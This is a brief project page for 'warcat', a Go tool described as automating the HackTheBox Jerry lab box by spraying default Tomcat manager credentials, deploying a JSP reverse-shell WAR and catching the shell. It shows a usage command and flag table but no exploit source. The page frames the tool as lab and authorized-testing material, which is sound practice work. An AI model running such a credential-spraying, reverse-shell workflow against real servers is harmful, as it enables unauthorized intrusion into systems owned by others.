---
title: warcat
date: 2026-11-26
description: Automates the HackTheBox Jerry box in Go.
repo: https://github.com/KalebHawkins/warcat
lastmod: 2026-11-26T23:11:02Z
tags: [go, tools, htb]
---

[warcat](https://github.com/KalebHawkins/warcat) automates the HackTheBox Jerry box. It sprays default Tomcat manager credentials, builds a JSP reverse-shell WAR, deploys it through the manager, catches the shell on a local listener, and reads the box's flags.

It is for systems you own or are authorized to test, like HackTheBox and other labs. The defaults are built for the Jerry box.

## Usage

```
warcat -t http://TARGET:8080 -l YOUR_VPN_IP -p 4444
```

| Flag | Short | Default | Meaning |
|------|-------|---------|---------|
| `--target` | `-t` | required | Tomcat base URL |
| `--lhost` | `-l` | required | Address the reverse shell connects back to |
| `--lport` | `-p` | 4444 | Local port for the listener |

`--lhost` is your HackTheBox `tun0` address, the one the target can route back to.
